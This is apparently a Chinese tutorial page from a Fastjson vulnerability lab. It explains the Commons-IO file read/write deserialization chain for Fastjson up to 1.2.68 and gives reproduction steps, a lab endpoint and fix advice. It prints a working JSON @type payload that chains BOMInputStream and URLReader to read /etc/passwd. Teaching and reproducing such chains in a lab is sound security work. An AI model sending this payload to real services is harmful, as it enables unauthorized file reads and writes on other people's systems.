---
id: commons-io-rw
title: Commons-IO 读写文件链
category: 文件读写
navLabel: 读文件(报错)
navOrder: 16
learnOrder: 30
difficulty: 进阶
affected: "<=1.2.68"
dependencies: commons-io
scenario: commons-io-rw
businessEndpoint: /app/api/profile/save
businessField: prefs
summary: 利用 BOMInputStream/ReaderInputStream/URLReader 读取文件，或 WriterOutputStream/FileWriterWithEncoding 写文件。
versions: <=1.2.68
---

# Commons-IO 读写文件链

## 概览
利用 BOMInputStream/ReaderInputStream/URLReader 读取文件，或 WriterOutputStream/FileWriterWithEncoding 写文件。

> 适用版本：<=1.2.68　依赖：commons-io

## 原理
- URLReader 读取 file:/// 或 http:// 资源
- BOMInputStream 报错回显实现盲读
- WriterOutputStream + FileWriterWithEncoding 写文件

## 调用链
点击右上「🔗 查看调用链」逐层展开：入口 → 解析/校验 → gadget → sink。

## 触发条件
- 存在 commons-io（2.0~2.6 或 2.7~2.8）
- 可控 @type 链

## 复现步骤
1. 读文件：构造 BOMInputStream + URLReader
2. 写文件：WriterOutputStream + FileWriterWithEncoding
3. 验证文件内容/marker

## Payload
```json
{"x":{"@type":"org.apache.commons.io.input.BOMInputStream","delegate":{"@type":"org.apache.commons.io.input.ReaderInputStream","reader":{"@type":"jdk.nashorn.api.scripting.URLReader","url":"file:///etc/passwd"}}}}
```

## 检测与修复
- 升级 commons-io/Fastjson
- 检测 URLReader/BOMInputStream 特征
- 限制 file 协议

## 业务场景绑定
- 业务端点：`/app/api/profile/save`
- 注入字段：`prefs`
- 在右侧「业务场景 → 个人中心/订单查询」中编辑该字段即可复现。
